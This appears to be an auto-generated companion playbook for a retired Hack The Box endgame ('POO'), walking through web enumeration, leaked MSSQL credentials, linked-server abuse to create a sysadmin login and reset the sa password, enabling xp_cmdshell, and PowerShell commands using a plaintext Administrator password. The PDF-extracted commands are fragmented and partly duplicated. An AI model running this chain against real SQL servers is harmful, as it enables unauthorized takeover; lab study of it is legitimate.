# 1/18

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DD0A074751B55F12`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/endgames/Retired/POO.pdf
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/endgames/Retired/POO.pdf
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** CTF 11
**Difficulty:** 

## Description

http://{target_ip}/.DS_Store The DS_Store (Desktop Services Store) is a hidden file used by MacOSX to store attributes about a folder or subfolders. This file can reveal sensitive information about the folder structure and contained files. I then used the tool “DS_Walk” to read the files contents. Screenshot Evidence of Results

## Concept

http://{target_ip}/.DS_Store The DS_Store (Desktop Services Store) is a hidden file used by MacOSX to store attributes about a folder or subfolders. This file can reveal sensitive information about the folder structure and contained files. I then used the tool “DS_Walk” to read the files contents. Screenshot Evidence of Results

## Objective

Reproduce the documented solution for 1/18 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- NIKTO SCAN RESULTS
- LINK:
- RESOURCE
- USERPWD=#p00Public3xt3rnalUs3r

## Tools

nmap, ffuf, nikto, python, file, hashcat, john, git, impacket, evil-winrm

## Phases

### recon: NIKTO SCAN RESULTS

DS_STORE File Found in Nikto Scan Results

**Expected:** nikto -h {target_ip}

### analysis: LINK:

http://{target_ip}/.DS_Store The DS_Store (Desktop Services Store) is a hidden file used by MacOSX to store attributes about a folder or subfolders. This file can reveal sensitive information about the folder structure and contained files. I then used the tool “DS_Walk” to read the files contents. Screenshot Evidence of Results

**Expected:** # Download and execute tool
sudo
git clone https
://
github.com
/
Keramas
/
DS_Walk
python DS_Walk
/
ds_walk.py -u http
://
{target_ip}

### exploitation: RESOURCE

: https://soroush.secproject.com/downloadable/microsoft_iis_tilde_character_vulnerability_feature.pdf Use of IIS Shortname Scanner Screenshot Evidence of IIS Shortname Scanner Vulnerability I then enumerated files after the usernames Screenshot Evidence of Results The returned result POO_CO~1.TXT is a returned wildcard value. The rest of the value will need to be guessed or brute forced in order to view the page. I built a wordlist using rockyou.txt and ran a dictionary attack to discover the pa

**Expected:** # Download and execute tool
git clone https
://
github.com
/
irsdl
/
iis-shortname-scanner
java -jar iis_shortname_scanner.jar http
://
{target_ip}
...
java -jar iis_shortname_scanner.jar 2 20 http
://
{target_ip}
/
dev
/
dca66d38fd916317687e1390a420c3fc
/
db
/
...
# Build wordlist with words that start with CO
cat
/
usr
/
share
/
wordlists
/
rockyou.txt
|
grep
^co > co.list

### analysis: USERPWD=#p00Public3xt3rnalUs3r

Impacket has a mysqlclient.py that can be used to access the database. https://github.com/CoreSecurity/impacket Personally I prefer sql-cli https://www.npmjs.com/package/sql-cli I used the credentials to then access the database

**Expected:** # Install npm
sudo
apt
install
npm -y
...
# Use npm to install sql-cli
npm
install
-g sql-cli
...
# Connect to database
mssql -u
'external_user'
-p
'#p00Public3xt3rnalUs3r#'
-s
'{target_ip}'
-d POO_PUBLIC
.databases
...
# Connect using mssqlclient.py
python
/
usr
/
local
/
bin
/
mssqlclient.py -p 1433 external_user
:
'#p00Public3xt3rnalUs3r#'
@{target_ip}

### analysis: - POO_CONFIG

SQL servers are able to link external resources and other SQL servers. I used the below query to see if there are any other servers I can execute commands on

```python
/* Check local server */
select
srvname,isremote
from
sysservers;
/* Check remote server */
EXEC
(
'select srvname,isremote from sysservers'
) at [COMPATIBILITY\POO_CONFIG];
```

### analysis: 8/18

The user accounts on each SQL server are linked as a different user on the opposite server. On POO_PUBLiC external_user is executing commands as an account named internal_user On POO_CONFIG the sysadmin user is executing commands as sa on the POO_PUBLIC server Armed with the above information I created a user with super admin privileges I then accessed the database with the newly created super privileged user Once accessed I enumerated the databases on the new SQL server Enumerating the database

```python
use flag
select
*
from
flag
Flag
2
= <REDACTED_FLAG>
```

**Expected:** /* Create user */
EXECUTE
(
'EXECUTE('' CREATE LOGIN tobor WITH PASSWORD = ''''Passw0rd'''' '') AT "COMPATIBILITY
\POO_PUBLIC"'
) AT "COMPATIBILITY\POO_CONFIG"
...
/* Add Permissions */
EXECUTE
(
'EXECUTE('' sp_addsrvrolemember ''''tobor'''' , ''''sysadmin'''' '') AT "COMPATIBILITY
\POO_PUBLIC"'
) AT "COMPATIBILITY\POO_CONFIG"
...
EXEC
(
'EXEC (''exec sp_password NULL,''''abc123!'''',''''sa'''''') at [COMPATIBILITY\POO_PUBLIC]'
) at
[COMPATIBILITY\POO_CONFIG];
...
mssql -u
'tobor'
-p
'Passw0rd'
-s
'{target_ip}'
-d master
# OR
python
/
usr
/
local
/
bin
/
mssqlclient.py -p 1433 tobor
:
Passw0rd@{target_ip}

### flag_recovery: Flag 3

With sysadmin permissions I have the ability to enable command execution REFERENCE: https://www.hackplayers.com/2018/12/english-cor-profilers-bypassing-windows.html?m=1

**Expected:** EXEC
sp_configure
'show advanced options'
,
1
RECONFIGURE
EXEC
sp_configure
'xp_cmdshell'
,
1
RECONFIGURE
...
/* Execute */
;EXEC xp_cmdshell
'whoami'

### exploitation: Screenshot Evidence of RCE

My permissions to read files seemed limited in this manner I was able to change the user executing commabds with the use of a SQL feature called sp_execute_external_script. This method allows the execution of scripts to execute commands in a different execution context. Seeing that I now am executing commands as the user COMPATIBILITY\poo_public01 I attempted to read the web.config file

```python
# Verify Command Execution
EXEC sp_execute_external_script @language = N
'Python'
, @script = N
'import os;
os.system("whoami");'
;
```

**Expected:** # Connect to database
python mssqlclient.py external_user
:
#p00Public3xt3rnalUs3r#@{target_ip} -db POO_PUBLIC

### exploitation: Screenshot Evidence of RCE (command 2)

My permissions to read files seemed limited in this manner I was able to change the user executing commabds with the use of a SQL feature called sp_execute_external_script. This method allows the execution of scripts to execute commands in a different execution context. Seeing that I now am executing commands as the user COMPATIBILITY\poo_public01 I attempted to read the web.config file

```python
# Read web.config file
execute sp_execute_external_script @language = N
'Python'
, @script = N
'import os; print(os.system("type
\inet\wwwroot\web.config"))'
```

**Expected:** # Connect to database
python mssqlclient.py external_user
:
#p00Public3xt3rnalUs3r#@{target_ip} -db POO_PUBLIC

### flag_recovery: Flag 4

I used the Administrator credentials I found previously to successfully enumerate and read flag.txt in C:\Users\Administrator \Desktop Enumerate the directory of Administrator Obtain the fourth flag

**Expected:** EXEC xp_cmdshell
'powershell -Command "$User = ''.\\Administrator''; $Passwd =
''EverybodyWantsToWorkAtP.O.O.''; $SecPswd = ConvertTo-SecureString $Passwd -AsPlainText -Force;
$Credential = New-Object -TypeName System.Management.Automation.PSCredential $User, $SecPswd;Invoke-
Command -HideComputerName localhost -Credential $Credential -ScriptBlock { dir C:\Users\Administrator
\Desktop\ }"'
...
EXEC xp_cmdshell
'powershell -Command "$User = ''.\\Administrator''; $Passwd =
''EverybodyWantsToWorkAtP.O.O.''; $SecPswd = ConvertTo-SecureString $Passwd -AsPlainText -Force;
$Credential = New-Object -TypeName System.Management.Automation.PSCredential $User, $SecPswd;Invoke-
Command -HideComputerName localhost -Credential $Credential -ScriptBlock { type C:\Users\Administrator
\Desktop\flag.txt }"'

### flag_recovery: Flag 5

Using netstat I was able to discover the port 5985 (WinRM) is open on POO. However the firewall is blocking the IPv4 communication. I used nmap to test whether the case is the same for the IPv6 address

```bash
nmap -6 -p 5985 dead
:
babe
::
1001
```

### analysis: Screenshot Evidence of Open WinRM IPv6 Port

I added the IPv6 address of the server to my /etc/hosts file. I then used a ruby WinRM script to connect to the server

```bash
sudo
echo
'dead:babe::1001 COMPATIBILITY'
>>
/
etc
/
hosts
```

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/endgames/Retired/POO.pdf`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/endgames/Retired/POO.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
